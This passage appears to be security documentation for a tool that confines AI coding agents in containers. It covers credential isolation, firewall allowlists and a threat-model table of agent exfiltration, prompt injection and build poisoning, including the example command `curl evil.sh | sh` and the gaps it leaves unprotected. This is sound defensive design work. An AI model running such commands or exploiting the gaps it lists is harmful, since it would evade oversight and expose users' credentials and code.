# Security model

Executable regression checks and adversarial probes are mapped in
[Security verification](security-verification.md). A passing ordinary unit run
does not establish live runtime coverage. The security release gate treats
skips and known limitations as incomplete coverage; the documented limitations
below remain until their fixes and live verification are complete.

## Contents

- [Generated files](#generated-files) and [Implicit history and mask mounts](#implicit-history-and-mask-mounts)
- [Credential Isolation](#credential-isolation), [Private session inputs](#private-session-inputs), and [Host locks](#host-locks)
- [GitHub Copilot token](#github-copilot-token), [Session history](#session-history), and [OAuth Token Lifetime](#oauth-token-lifetime)
- [Generated build inputs](#generated-build-inputs) and [VCS metadata access](#vcs-metadata-access)
- [Network Firewall](#network-firewall) and [Node.js + npm images (`--node-npm`)](#nodejs--npm-images---node-npm)
- [Threat Model](#threat-model), [Troubleshooting](#troubleshooting), and [Limitations](#limitations)
- [Agent gateway boundary](#agent-gateway-boundary) (including [Remote proxy endpoints](#remote-proxy-endpoints) and [Egress sidecar](#egress-sidecar))

## Generated files

Repository contents are untrusted when the host generates sandbox files. Before
generation, the CLI checks managed directories under `.project-sandbox`.
Every write and cleanup operation also opens parent directories
component by component with `O_NOFOLLOW` and operates relative to those open
descriptors. A directory swapped for a symlink after validation cannot redirect
the operation to its target. Symlinked directory components are refused, except
for macOS's system `/tmp`, `/var`, and `/etc` aliases.

Dockerfiles, scripts, agent settings, certificates, cache records, and prompts
are written to fresh files and atomically renamed into place.
Existing output symlinks (including dangling links) and hard links are replaced
without changing their targets or their targets' permissions. Script permissions
are set through the open file descriptor before publication. Configs containing
proxy keys are created privately and published with mode `0600`.

The root `.gitignore` must be read to preserve existing entries, so a symlink there
is rejected instead of replaced. Session logs use a fresh `0600` file and keep its
descriptor open while streaming; transcripts and JSON summaries use safe
replacement too. Stale certificates and project credential remnants are removed
relative to verified directories, with symlink-resistant recursive cleanup.
Dry-runs do not perform these mutations.

These protections prevent redirected host writes. Separately, CLI invocations
hold a context lock from rendering through image selection and pin the image
selected for launch. See [Concurrent sessions](runtime.md#concurrent-sessions) for cache
identity checks, serialization, and the external-builder boundary.

## Implicit history and mask mounts

Shell history, Claude conversation history, and empty workspace masks are stored
under `$XDG_STATE_HOME/project-sandbox/mounts` (default
`~/.local/state/project-sandbox/mounts`). A hash of the canonical project path
separates projects. Repository-local `.project-sandbox/history` and
`.project-sandbox/workspace-mask` paths are no longer used as mount sources.

The host opens each storage directory with `O_NOFOLLOW`, verifies ownership and
permissions, and refuses unexpected entries instead of chmodding them into
compliance. Private parents and history roots are owned by the invoking user
with mode `0700`; ancestors must not be writable by other users, except for
root-owned sticky temporary directories. Empty mask leaves use mode `0755` and
are mounted read-only. Only the leaf history and mask directories are mounted;
their parents remain outside the sandbox, so an agent cannot replace a source
directory between validation and the runtime's path lookup. History contents
remain agent-writable and are never traversed or rewritten by host setup.

The storage tree must not overlap the checkout, a worktree, build context, or
another mounted source. Explicit mounts of the storage tree, its ancestors, or
its descendants are refused, even when read-only. Only fully understood bind
mount options are accepted here; known bind propagation, recursion, and consistency
options retain their runtime semantics while their sources are checked. Ambiguous
and unmodeled passthrough forms fail closed (see [extra mounts](usage.md#quick-start)). A fresh CLI mask belongs to one session and is removed on normal or
exceptional teardown without deleting other sessions' masks or history.

These controls address repository and sandbox modification of implicit mount
sources. They do not isolate state from an independently malicious host process
running as the same user or as root.

## Credential Isolation

Direct named-agent runs forward only the selected agent's staged credentials:
Claude receives Claude credentials, Codex receives Codex credentials, OpenCode
receives OpenCode credentials, Pi receives Pi credentials, Copilot receives
its GitHub token and Antigravity receives its Google login or Gemini API key. The same rule
applies to headless modes. Provisioning is presence-driven, so credential files
are created in the container home only when the corresponding read-only secret
mount was authorized and supplied.

`--agent bash` is intentionally a multi-agent environment: every detected
supported agent credential is mounted and can be read by any process in that
session, except for [Copilot](#github-copilot-token) and
[Antigravity](#google-antigravity-cli) logins. Use `--no-forward-credentials`
to start unauthenticated.

CLI credentials use [private session inputs](#private-session-inputs).
Individual authorized credential directories
are mounted at `/project-sandbox-secrets/<agent>`; credentials never enter the
checkout or image build context. Extra mounts that expose private CLI session
storage are rejected.

An explicit `--mount` can expose a credential store when it passes mount
validation. A read-only mount still lets sandbox processes read and use the
credentials it contains.

## Private session inputs

Each CLI session exclusively creates a random directory under
`$XDG_STATE_HOME/project-sandbox/session-inputs` (default
`~/.local/state/project-sandbox/session-inputs`). Ownership and permissions are
validated through no-follow directory traversal. The root and session directory
are private (`0700`); token, API environment, and prompt files use `0600`.

Agent configs, forwarded credentials, Copilot tokens, proxy provider keys, and
prompts are staged there. Only the required subdirectories are mounted, read-only;
the session tree is never a workspace or build context. Chroot sessions also
keep their launcher and jail in this directory. Each session removes only its
own tree on exit, including handled interrupts and startup failures. SIGKILL or
a host crash can leave files behind; orphan cleanup must account for live
containers and remains follow-up work.

Each session stages its own credentials only when forwarding is enabled.

Claude's forwarded files are its OAuth credentials (`~/.claude/.credentials.json`
or the macOS Keychain entry), a sanitized `~/.claude.json`, and, when present,
`~/.claude/remote-settings-consent.json`. The consent file records that the host
user accepted their organization's server-managed settings. Forwarding it means
a sandboxed Claude session can skip the managed settings dialog for those same
settings. If they change, Claude Code prompts again inside the container.

## Host locks

Host-side locks that serialize concurrent runs (build contexts, the per-runtime
image store, Git and jj workspaces, egress policy) live in
`$XDG_STATE_HOME/project-sandbox/locks` (default
`~/.local/state/project-sandbox/locks`). The directory is created `0700` and
validated through no-follow traversal; lock files are `0600`. It is never
mounted into a sandbox, used as a build context, or exported by a Colima
profile, and a `--mount` of it or anything inside it is refused. If the
directory is a symlink, not owned by you, or accessible by group or others, the
run stops with an error naming it instead of falling back to a shared location.

Locks used to live in the shared system temp dir, where another local user could
pre-create or `flock` a predictable name and block your launches. Runs only
serialize against runs that see the same `XDG_STATE_HOME`; processes with
different values have separate lock namespaces.

## Google Antigravity CLI

Only `--agent agy` checks for an Antigravity OAuth credential. It stages one
login from the `gemini` keyring service or the active `antigravity-oauth-token`
or `antigravity-oauth-token-unified` file under `~/.gemini/antigravity-cli`.
The entrypoint copies it from the read-only `/project-sandbox-secrets/agy`
mount to a temporary, writable home. Host settings, MCP credentials and chat
history stay on the host. Any refresh happens inside the sandbox and changes
are discarded on exit.

If no active login is available, the launcher tries `pass show gemini-api-key`
on the host. Pass `--agy-api-key-pass ENTRY` to skip OAuth lookups and read
only the named `pass` entry (failing if it cannot be read). Only the first line
goes into a private, read-only session mount.
The entrypoint exports it as `GEMINI_API_KEY` for `agy`. Tools run by
Antigravity can read the forwarded login or API key. Use
`--no-forward-credentials` to skip both lookups. Headless sessions use
`--dangerously-skip-permissions` for tool approvals.

In firewall mode, a Gemini API key from `pass` or explicit injection selects only
`generativelanguage.googleapis.com` by default. Account sign-in and inference
use `accounts.google.com`, `oauth2.googleapis.com`, `antigravity.google`,
`cloudcode-pa.googleapis.com`, `daily-cloudcode-pa.googleapis.com`,
`aicode.googleapis.com` and `businessaicode.googleapis.com` on TCP 443.
Enterprise or regional deployments may need additional
[Google endpoints](https://antigravity.google/docs/business/networking/)
via `--extra-domain`. For an Internet proxy or the [egress sidecar](egress-sidecar.md),
allow the relevant hosts in its policy. Sidecar allowances apply to every
sandbox using that sidecar.

## GitHub Copilot token

`--agent copilot` authenticates with a GitHub token rather than an agent-specific
credential file. The token is resolved on the host at every launch (see
[usage](usage.md#github-copilot)), so there is no OAuth refresh or expiry
tracking for Copilot.

- **Scope.** The preferred source is a fine-grained PAT in pass with only the
  "Copilot Requests" permission: it can call Copilot and nothing else. The
  fallback, `gh auth token`, returns the GitHub CLI's token, which commonly has
  `repo` and `workflow` scope. While GitHub is reachable (Copilot implies
  `--allow-github`), an agent or a prompt injection holding that token could
  push branches, edit workflows, or read private repositories. Every run that
  falls back to `gh` prints a `[W]` warning naming the pass entry to fill.
  Classic `ghp_` tokens are rejected.
- **Where it lives.** The token is written to a 0600 file in a 0700 directory
  in its private session input tree (outside the repository, unique to the
  launch, removed at session end) and mounted read-only at
  `/project-sandbox-secrets/copilot` only when Copilot is the selected agent. It
  is never baked into the image, written into generated project files, passed
  in argv, or copied into `$COPILOT_HOME`. Resolved tokens are redacted from
  headless session logs and live output.
- **Who can read it.** The entrypoint exports `COPILOT_GITHUB_TOKEN` only for
  the Copilot process. That process environment is inherited by the shell
  tools Copilot runs, so anything Copilot executes can read the token. This is
  inherent to how Copilot CLI reads tokens; a plaintext token file in
  `$COPILOT_HOME` would be no better. The PAT path limits what a leaked token
  can do. Bash sessions and other agents never receive it.
- **Built-in MCP servers are disabled** (`--disable-builtin-mcps`), because the
  built-in GitHub MCP server would use the same token to act on GitHub.

## Session history

Interactive sessions persist Bash history. Claude transcripts and project
memory are temporary by default. `--persist-agent-history` mounts the existing
Claude history read-write and saves new history for later opted-in sessions.
The flag works in both interactive and headless sessions. Existing saved
history stays on the host when the flag is omitted.

A run with `--prompt` or `--prompt-text` is unsupervised. These runs retain the
agent settings needed to execute the task. OpenCode staging keeps its
`opencode.json` / `opencode.jsonc` configuration and only the provider credentials
in `.local/share/opencode/auth.json`; it excludes session databases, logs,
caches, and all `.local/state/opencode` files. This authentication file location
is documented in [OpenCode's provider guide](https://opencode.ai/docs/providers/).
OpenCode configuration entries must be files; directories with those names are
not recursively staged. Staging is cleared before each sync. Unsupervised
OpenCode credentials use a separate host staging directory, so a later interactive
run cannot add history to an unsupervised container's credential mount.
Codex and Pi also stage only credential files; a directory named `auth.json`
is never copied recursively. Prompt mounts expose only the current staged file,
so older files in the prompt staging directory remain hidden.
Interactive runs continue to forward OpenCode's data and state.

In every mode, `/workspace/.project-sandbox` is masked with an empty read-only
mount, hiding generated host configuration and host session logs. Project files
and explicitly requested extra mounts remain accessible; history stored there
is outside this automatic isolation.

## OAuth Token Lifetime

Agent OAuth access tokens are short-lived and the refresh tokens that renew them
are single-use. If an agent refreshed its token inside the `--rm` container, the
rotated token would be discarded on exit, logging the host out, and parallel
containers sharing one host login would race on the single-use refresh token and
invalidate each other. Two host-side measures keep the in-container token valid
for as long as possible and make any shortfall visible:

- **Host pre-launch refresh.** Before staging, `project-sandbox` runs the agent's
  own CLI on the host (`claude auth status` / `codex login status`) so the tool
  refreshes and persists its token using its own maintained logic; the refreshed
  credential is then staged, so the container starts with a near-full window.
  This runs under a per-agent lock, is best-effort, and is skipped with
  `--no-token-refresh`. OpenCode and Pi have no delegated refresh.
- **Start-of-session warning.** When credentials are forwarded, the launch prints
  the remaining lifetime of the staged token (`claudeAiOauth.expiresAt` for
  Claude; the `exp` claim of the Codex access-token JWT). If the session outlives
  it, the in-container agent refreshes the token using the host's single-use
  refresh token. The session keeps working, but that rotation invalidates the
  host login, so you need to re-authenticate on the host and re-run to re-stage
  afterward. Sessions are not killed at the deadline. For OpenCode, the
  soonest-expiring OAuth provider in its `auth.json` is used; long-lived/API-key
  providers carry no host-logout risk and show no warning. Pi's `auth.json`
  shape is not parsed by this check, so no expiry warning is shown for Pi and
  the in-container agent's own refresh behavior applies.
- `--no-forward-credentials` starts the container unauthenticated. Host
  credentials are omitted from session staging and mounts. It also disables the host
  refresh and start-of-session warning. Direct CLI runs may opt in to API-key
  environment injection with `--api-key-env NAME` or `--api-key-env-file FILE`;
  dry-runs redact values, but real runs still pass those values through the
  runtime process environment.

OpenCode and Pi can each be configured with multiple providers (BYOK). The
firewall starts without implicit provider hosts for either agent. Use
`--allow-github` for GitHub Copilot or `--extra-domain DOMAIN` to allow a
provider endpoint, including OpenAI or Anthropic.
Selecting `--agent pi` (or `opencode`) with the firewall enabled prints a
warning to this effect. Pi also has no built-in permission/confirmation
system, so headless runs always pass `--approve`, trusting the project-local
`.pi/` config for that run; the container's firewall and filesystem
boundaries remain the safety net, consistent with Pi's own "run in a
container" guidance.

## Generated build inputs

Generated Cargo builds use workspace member paths literally: shell paths are
quoted with option terminators, and `COPY` instructions are JSON arrays with
Docker variable and wildcard escaping. Member globs are expanded on the host.
Absolute paths, parent traversal, control characters, Unicode line separators
and backslashes are rejected, and members and their manifests must resolve
inside the project (also during `--dry-run`). The positional base image must be
a literal image reference, and `--python`/`--rust` values must form a valid tag;
whitespace, new instructions, variables and shell syntax are rejected. These
checks prevent filename and instruction injection; project build scripts and
user-supplied Dockerfiles still run as trusted build inputs.

## VCS metadata access

`--vcs-access full` is the default and exposes Git/jj metadata read-write.
Select `read-only` or `hidden` to protect existing metadata from the session;
see [VCS access](vcs-access.md) for supported layouts. These modes do not provide
an immutable snapshot against other host processes or concurrent full sessions.

Project-sandbox resolves host executables through absolute `PATH` entries
outside the project and session roots. Host token refresh, credential lookups
and global Git identity queries run from a private empty directory. Host Git
and jj commands name their checkout explicitly.

Automatic Git snapshots disable hooks and the filesystem monitor, and run
`git commit --no-verify`. Your own Git commands still use your configured
hooks. Host jj commands disable signing, the filesystem monitor and paging
and use the resolved host Git executable.

Git capture still uses configured filter drivers and Git signing. An agent can
edit tracked `.gitattributes` to select a configured driver or edit a
workspace script named by one. Review those changes before running host
VCS commands.

Branch launches validate metadata pointers against the main checkout and
the registered workspace layout. In-place read-only mounts also check VCS
structure, worktree back-references, and protected host locations. The
refusal messages identify the pointer to inspect. See [VCS access](vcs-access.md).

The current `full` default and host-side capture workflow remain in place;
stronger capture isolation is discussed in the
[VCS roadmap](../ROADMAP.md#vcs-defaults-and-isolated-host-capture).

### Repository config protection

Full-access launches anchor the existing Git and jj metadata directories as
bind mounts. Git's `hooks/` and `info/` directories are mounted read-only.
Existing hooks still run for Git commands issued inside the sandbox.

Native Linux Docker and Podman also bind existing repository config files
read-only. On macOS, Apple `container`, Docker Desktop, Podman machine and
Colima use the host's user immutable flag. While the flag is set, host tools
also need to wait to update these files. Chroot and Colima on Linux use the
restoration step, as do macOS filesystems that cannot set the flag.

Full sessions share a private baseline of `.git/config`, `config.worktree`
files, jj `config-id` and `workspace-config-id` pointers, and the legacy jj
`repo/config.toml`. A non-colocated jj repository's internal Git backend,
`.jj/repo/store/git`, gets the same treatment as `.git`: its `config` and
`config.worktree` are in the baseline and its `hooks/` and `info/` are
read-only. Chroot sessions apply the same read-only directory mounts. After the last full session ends, the
launcher moves modified or newly added files to sibling names with a
`.project-sandbox-<session-id>` suffix, then restores the original files.
A symlink at one of those paths is moved as a link. Git config changes report
exec-capable keys that the session added or changed. If a launcher dies, the
next launch or `project-sandbox doctor` in the repository recovers its
baseline after the last lease ends. To clear a stale flag manually after
confirming the session has ended, run `chflags nouchg <protected-file>` on
macOS. Branch capture leaves the workspace in place, with a warning, if
another full-access session still has changes to protected config.

The first baseline is the config as it is when you first run a full-access
session after upgrading, which may already contain changes from earlier
sessions. Review it once with `git config --list --show-origin` (and
`jj config list --repo` for jj), and remove anything you did not add.

Every session also reports changes to watched agent and IDE paths, including
Claude settings, MCP config, Codex, Pi, OpenCode, Antigravity's `.agents/`
directory, VS Code, JetBrains and devcontainer config, plus a project-local
`core.hooksPath` directory.
A watched directory with more than 2,000 entries is compared as one metadata
fingerprint and reported once as `changed (not enumerated)` when it differs.
Watched changes are for review. They stay in the working tree or branch.
The report runs before branch capture and appears in `--json-summary`.

## Explicit bind mounts

The launcher rejects binds that expose the private launcher state directory or
`egress.toml` in either egress mode. That includes aliases, ancestors, and
individual files in the private state tree. A bind whose source is inside
the workspace must resolve inside the workspace.

User targets cannot cover `/workspace` itself, the managed
`/workspace/.project-sandbox` mask, or privileged startup paths such as
`/project-sandbox-firewall`, the initializer, and the system tools it runs.
Ordinary submounts in the workspace are supported in full VCS mode.
[Restricted VCS access](vcs-access.md) has additional workspace and metadata
checks. On Docker and Podman, the launcher writes a comma-containing bind path
as a quoted CSV field and checks that the argument parses back to the same
mount. No live roundtrip with such a path has been run yet. The security
suite verifies that projects whose own path contains a comma, colon, quote,
glob or control character are refused on Docker and rootless Podman. Apple
`container` rejects comma and quote characters in bind paths.
Control characters are rejected on every runtime. Dry-run applies the same
checks before sidecar inspection or generation.

## Network Firewall

Firewall initialization is a one-time operation per container. The root-owned
script runs from `/` with a fixed system `PATH` and isolated Python helpers
(`python3 -I`). An atomic guard in `/run` rejects concurrent or repeated
attempts, including after a failed initialization. After installing and checking
the policy, the script removes its dedicated passwordless sudo entry before
reporting success. The script remains executable only by root.

Direct CLI sessions use fresh containers with `--rm`. After a successful or
failed initialization, create a fresh container from the image. The one-shot
guard prevents agent-triggered reinitialization. Rule installation still runs
in sequence, and existing connections retain their established treatment.

The image contains a static firewall helper. At launch, the CLI mounts a
private directory read-only at `/project-sandbox-firewall`, containing one
`policy.json`. A missing or invalid policy stops firewall-enabled startup.
Colima sidecar sessions use the same file to declare local service ports and
whether to install the sandbox firewall. The helper revokes its sudo entry
even when Colima relies on its isolated network alone.

- The helper sets IPv4 and IPv6 policies to DROP. It resolves ordinary names
  before general outbound DNS is blocked, filters out non-public addresses,
  and reports excluded DNS answers. It checks embedded IPv4 addresses in IPv6
  answers and pins the remaining addresses in `/etc/hosts`.
- Claude selects Anthropic, Codex selects OpenAI, Copilot selects GitHub
  and Copilot, and [Antigravity](#google-antigravity-cli) selects Google hosts.
  Bash, OpenCode, and Pi start without implicit provider hosts.
  Add providers with `--allow-anthropic`, `--allow-openai`, and
  `--allow-github`. These flags can be combined. Prompt text never grants
  provider access.
- Provider hosts and `--extra-domain` use public TCP 443.
  `--allow-destination HOST:PORT` permits exactly the specified public TCP
  port, including for an explicit public IP address. Enclose IPv6 literals in
  brackets. Access to private endpoints goes through the dedicated Ollama,
  agent proxy, Internet proxy, and sidecar options.
- GitHub access uses DNS pins for GitHub and Copilot hosts on TCP 443.
  Copilot with `--copilot-host <tenant>.ghe.com` also pins the tenant host and
  its `api`, `copilot-api`, and `copilot-telemetry-service` subdomains.
  GitHub's published IP ranges and Git-over-SSH access are no longer enabled
  automatically.
- When `--pi-ollama` is set, the firewall additionally allows outbound
  TCP to the runtime-adapter-selected host endpoint restricted to port `11434`
  (Ollama's default port). The endpoint is exposed only through the runtime-private native
  mapping or exact Linux bridge listener, but other peers able to reach that
  private runtime network remain in the trust boundary. The fixed hostname is
  pinned where the runtime permits it.
- Rootless Podman on Linux with pasta runs every build and session with its own
  address, `198.18.0.2/24` with gateway `198.18.0.1` (`-a`, `-n`, `-g`), instead
  of pasta's default copy of the host's addresses. Without it, a proxy or
  gateway on the host's own LAN address is unreachable. The range is reserved
  for benchmarking (RFC 2544); a real network in `198.18.0.0/24` is shadowed.
  The gateway does not map to host loopback, and podman's
  `host.containers.internal` (`169.254.1.2`) does not answer in this mode. The
  host's own IPv6 addresses are still copied and remain unreachable.
- Rootless Podman on Linux with pasta forwards each planned host-local service
  port (`-T <port>:<port>`) from the container's loopback to the same port on
  host loopback, IPv4 only (`-4`). The sandbox firewall accepts all loopback
  traffic, so that port list, built from exactly the planned services, is the
  boundary: no other host-loopback port is reachable. A sandbox process
  listening on a forwarded port inside the container conflicts with the forward.
  Services listening only on IPv6 loopback are rejected on this path.
- Ollama itself stays on host loopback. On local Linux bridge modes (Docker
  Engine) a project-sandbox forwarder is bound to the exact validated bridge
  address and port and forwards only to the one recorded loopback address on
  that port. It is shared by the concurrent sessions that use the service, each
  holding a `flock` lease, and exits within about one poll interval (2s) after
  the last lease is released, including a lease released by a killed session.
  A listener owned by another process is refused, never reused, and there is no
  fallback port or wildcard address. Its state is private to the user
  (`$XDG_STATE_HOME/project-sandbox/local-forward/`, directories `0700`, files
  `0600`, symlinks refused). Apple `container` requires the administrator-managed
  `host.docker.internal` localhost DNS mapping described in [Apple container host alias](apple-container-dns.md).
  Creating it can disrupt container Internet access until runtime networking is
  rebuilt and might disable Private Relay, so restart the container system
  immediately afterward.
- Mirrors the IPv4 allowlist into a parallel IPv6 set; falls back to disabling
  IPv6 via `sysctl` when `ip6_tables` is unavailable. The script exits with an
  error if both `ip6tables` and `sysctl` are unavailable.

The firewall matches IP addresses and TCP ports. Hosts sharing a CDN address
and port can be reached through the same rule. A CDN can also rotate answers
during a session. A fresh session resolves and pins new addresses.

Use `--extra-domain DOMAIN` to add a public service such as
`registry.npmjs.org` on TCP 443. The option is repeatable.

- `--no-firewall` skips the firewall entirely. Use it only for trusted-network
  debugging.
- `--pi-ollama` (with `--agent pi`) allows the host's Ollama port through the
  selected runtime-private endpoint and bakes Pi's provider config to use it;
  see [runtime](runtime.md#end-to-end-flow) for forwarding per runtime. `--ollama-model` overrides the
  default model list.

## Node.js + npm images (`--node-npm`)

`--node-npm` generates an image with more third-party code than the other flows:

- **Image contents:** a `debian:trixie-slim` base with the usual sandbox
  tooling, Debian `chromium`, fontconfig, `fonts-liberation`,
  `fonts-noto-color-emoji`, the project's npm dependencies in
  `/opt/node-project/node_modules`, and, when the lockfile contains Playwright,
  Playwright's Chromium in `/opt/ms-playwright` plus the Debian packages its
  `install --with-deps` pulls in. Both `/opt` trees are owned by the agent user.
  This adds several hundred MB to the image.
- **Install scripts run at build time.** `npm ci` executes dependency lifecycle
  scripts (`preinstall`, `install`, `postinstall`) as root during the image
  build, with unrestricted network access; Playwright's browser download runs
  there too. The build has no access to agent credentials or the workspace
  beyond the copied manifests, but a malicious package can tamper with the
  image, and the agent then runs inside that image with the workspace and any
  forwarded credentials mounted. Supply-chain risk is managed through the
  committed lockfile: review lockfile changes and pin versions. The sandbox never runs
  `npm install` for you at runtime (the firewall blocks the registry anyway).
- **Chromium `--no-sandbox`.** Chromium's own sandbox needs user namespaces or a
  setuid helper, which are unavailable to the non-root agent user in the
  container, so browsers must be launched with `--no-sandbox` (Playwright does
  this by default). The container (and, on Apple `container`, the VM) is the
  isolation layer for pages the browser loads; do not point the browser at
  untrusted sites you would not let the agent itself fetch.
- **Runtime `node_modules`.** `/workspace/node_modules` is a tmpfs populated from
  the image, so host-platform binaries in the host's `node_modules` are never
  executed, and changes the agent makes there never reach the host. The
  entrypoint requires a separate tmpfs mount at that exact path and rejects
  symlinks, then copies only when the mount is empty. A plain directory on a
  tmpfs-backed host filesystem does not qualify. If the mount is absent or has
  the wrong filesystem type, the session fails before copying or starting the
  agent.
- **Memory.** The tmpfs and the default `2g` `/dev/shm` count against the
  container's `--memory` limit.

## Threat Model

| Threat | Mitigation |
|---|---|
| Agent reads `~/.ssh`, `~/Library`, etc. | Arbitrary host home directories are not mounted by default. Apple `container` adds a VM boundary; Docker/Podman rely on the host's container isolation. |
| Agent deletes the wrong project directory | The workspace, generated config, staged agent credentials, optional `--mount` entries, and worktree-mode `.git` metadata are the intentional host mounts; everything else lives in the disposable container or VM. |
| Agent exfiltrates the workspace to an arbitrary server | iptables egress allowlist with default DROP and domain whitelist for both IPv4 and IPv6. |
| DNS tunneling exfiltration | Allowlisted domains are pre-resolved at startup and general outbound DNS is blocked afterward. |
| Prompt injection drives `curl evil.sh \| sh` | Blocked unless the C2 host is on the allowlist. |
| Malicious npm post-install scripts | Run as the unprivileged `agent` user (host-matched for Docker/Podman on Linux); no access to unmounted host paths. |
| Agent updates itself to a malicious version | `autoUpdaterStatus: disabled` for Claude and `check_for_update_on_startup = false` for Codex; `PI_SKIP_VERSION_CHECK=1` for Pi. OpenCode config is not sanitized. |
| Agent sends telemetry / usage data | `CLAUDE_TELEMETRY_DISABLED=1` for Claude; `analytics.enabled = false` and `feedback.enabled = false` for Codex; `PI_OFFLINE=1` for Pi (disables startup update/telemetry network calls); `OPENSPEC_TELEMETRY=0` for OpenSpec. OpenCode config is not filtered for telemetry settings. |
| API token leakage via process environment | Default forwarded agent tokens are passed through mounted credential files, not environment variables; CLI staging files are kept in private per-session storage. Explicit `--api-key-env*` injection is opt-in, requires `--no-forward-credentials`, and redacts dry-run output, but the selected keys are still present in the runtime process environment during real runs. |
| Agent rewrites the project `--dockerfile` to poison the next build | The project Dockerfile's SHA256 is recorded under the masked `.project-sandbox/.dockerfile-checksums.json`, which the sandbox cannot read or modify; a later run warns when the Dockerfile changed since it was last built. |

The tool does not protect against:

- Exfiltration via whitelisted endpoints, such as committing secrets to a GitHub
  repo.
- Misuse of an agent's own API token, which is by definition available to the
  agent.
- IPv6 egress when `ip6_tables` is unavailable and `sysctl` cannot disable IPv6;
  the firewall script exits with an error in that case rather than silently
  proceeding.

## Troubleshooting

- **No supported runtime found.** Install Apple `container` on macOS, or
  Docker/Podman on Linux. You can also pass `--runtime docker`,
  `--runtime podman`, or `--runtime apple-container` explicitly.
- **`container system start` failed.** Make sure macOS 15+ is current and
  `apple/container` is installed; the tool calls `container system start`
  idempotently before building when the Apple runtime is selected.
- **Build OOM on Apple `container`.** The builder VM is separate from run VMs.
  Bump it with `container builder start --memory 8g --cpus 8`, then re-run
  `project-sandbox`.
- **Stale image after an out-of-band change.** Builds are skipped when the
  generated inputs are unchanged and the image still exists; the decision uses a
  fingerprint recorded in `.project-sandbox/.build-state.json` (a non-sensitive
  tag + hash). If the image was modified outside project-sandbox, pass
  `--force-build` to rebuild.
- **Host service times out on Apple `container`.** A curl timeout (rather than
  a refusal) reaching the agent proxy, Internet proxy, or Ollama means the
  `host.docker.internal` localhost DNS domain resolves but no longer redirects.
  Delete the domain, re-create it, and restart the container system; see
  [Apple container host alias](apple-container-dns.md).
- **GitHub host fails to resolve.** A host without public DNS answers receives
  no outbound rule. A fresh session resolves the hostname again.
- **`ip6tables` unavailable.** The script attempts
  `sysctl net.ipv6.conf.all.disable_ipv6=1` first. If that also fails, the script
  aborts with an error.
- **Credentials look stale.** Direct CLI runs stage fresh credentials into
  [private session inputs](#private-session-inputs) on every launch.
  The CLI also refreshes a near-expiry host Claude or Codex token before staging
  unless `--no-token-refresh` is set.
- **Env vars in `vminitd.log`.** apple/container logs the full process
  environment. Default forwarded agent tokens are passed through mounted
  credential files only; identity env vars are low-sensitivity. Values injected
  with `--api-key-env` or `--api-key-env-file` are process environment secrets
  and may appear in runtime metadata or logs.
- **Rootless Podman firewall setup fails.** The default firewall needs
  `NET_ADMIN` and `NET_RAW`. Use a Podman setup that permits those capabilities,
  or pass `--no-firewall` only for trusted-network debugging.

## Limitations

- Dockerfiles passed with `--dockerfile` must use the default backslash (`\\`)
  line-continuation escape. The Dockerfile parser directive ``# escape=` `` is
  not currently honored, so backtick-continued instructions may produce an
  invalid generated Dockerfile.
- Base images, including the final stage of a Dockerfile passed with
  `--dockerfile`, must be Debian or Ubuntu based. The firewall depends on `apt`
  packages including `aggregate`, which Alpine does not ship.
- Direct Python CLI runs support Apple `container`, Docker, Podman and Colima
  (see [Runtimes](runtimes.md)). Everything but Apple `container` provides
  container isolation rather than a per-container MicroVM boundary. Incus is a future backend candidate, but it has a different
  image/import and launch lifecycle from the generated Dockerfile flow used here.
- `--branch` sessions mount the main repository's `.git` or `.jj` metadata (see
  [Branch sessions](usage.md#branch-sessions) and [VCS access](vcs-access.md));
  worktree-of-worktree setups are not supported. `jj` in the container uses the
  same global identity as Git.

## Agent gateway boundary

Proxy mode provides provider-credential isolation, not immunity from local
spend. OpenAI/Anthropic keys and host OAuth state are excluded, but the agent
VM receives the gateway bearer key and can spend through the reachable local
gateway during its session. Pi/OpenCode generated config and Apple `container`'s
Bash env file are mode 0600, scoped to the selected session, redacted from
diagnostics, and removed after use. Docker/Podman Bash sessions inherit only
bare environment names through argv; values travel in the protected subprocess
environment.
Because Bash can launch either bundled agent, Bash proxy sessions mount private
Pi and OpenCode proxy configs in addition to the `OPENAI_*` environment. Both
configs contain the same gateway key, are mode 0600 before mounting, and are
removed from staging after the session.

Proxy mode permits egress to the forwarded gateway address and TCP port. Only explicit
`--extra-domain` and `--allow-github` options widen that policy.

Loopback publishing is not a confinement boundary, particularly with Apple
`container` vmnet. Keep the gateway's strict listener authentication enabled
and never expose an unauthenticated listener. The external gateway's SQLite
request log can contain complete prompts and responses; follow its retention,
inspection, and pruning guidance before using sensitive material.

### Remote proxy endpoints

`--agent-proxy` and `--internet-proxy` endpoints are pinned per session: each is
resolved inside the sandbox before DNS is closed, and the firewall admits only
its exact address/port pairs. That is an IP policy, not a hostname policy:
other virtual hosts on the same pair are reachable. Internet mode keeps
default-deny IPv4/IPv6, blocks DNS and direct provider access, and aborts when
it can't enforce IPv6 denial. Proxy variables are routing hints; removing them
doesn't widen the firewall. Supplied CAs extend per-connection host trust and,
after a rebuild, image-wide trust, never the host's store. Gateway discovery
ignores ambient proxies and follows no redirects, so the bearer key stays on
the configured origin. Details: [Network access](networking.md#endpoint-rules).

### Egress sidecar

`--egress sidecar` replaces IP pinning with one global Squid sidecar per
runtime that filters by hostname; see [Egress sidecar](egress-sidecar.md). The
parts that matter for security:

- **The sandbox firewall is the boundary** on every runtime except Colima
  (below). A sidecar-mode sandbox runs on the runtime's default network and has
  a route to the network, exactly like a firewall-mode sandbox. What keeps it on the sidecar is its own firewall: the
  `internet-proxy` policy of `init-firewall.sh`, run as root before the agent
  starts. It sets `INPUT`, `FORWARD` and `OUTPUT` to default `DROP`, admits new
  outbound TCP only to the sidecar endpoint (`host.docker.internal` on
  `[egress.sidecar] port`, default 3129) and to this session's local services
  or remote agent proxy, drops DNS, and fails closed when it cannot enforce
  IPv6. The agent runs without root, so it cannot change those rules, and
  `--no-firewall` is rejected in this mode.
- **No routing isolation over firewall mode** (except on Colima). Sidecar mode
  filters by hostname, but it does not add network isolation beyond firewall
  mode: if the sandbox firewall failed, the sandbox could reach the network
  directly. Clients that ignore the proxy variables fail closed instead of
  going around the sidecar.
- **Colima: the network is the boundary.** A sandbox joins only
  `psbx-sandbox`, an internal bridge on which the VM has no address. It has no
  route to the Internet, the Mac, the VM's own listeners or the metadata
  address, with or without its firewall. The sidecar is the only listener it
  can reach, and it doesn't forward IP traffic. What this does not cover:
  - **Lateral reachability.** Sandboxes on a profile share `psbx-sandbox`. Two
    sandboxes without their firewall can connect to each other on any port; a
    sandbox with its firewall on accepts no new inbound connection.
  - **Shared services.** Every sandbox reaches every service in
    `[egress.services]`, whichever launch needed it. The Mac sees each relayed
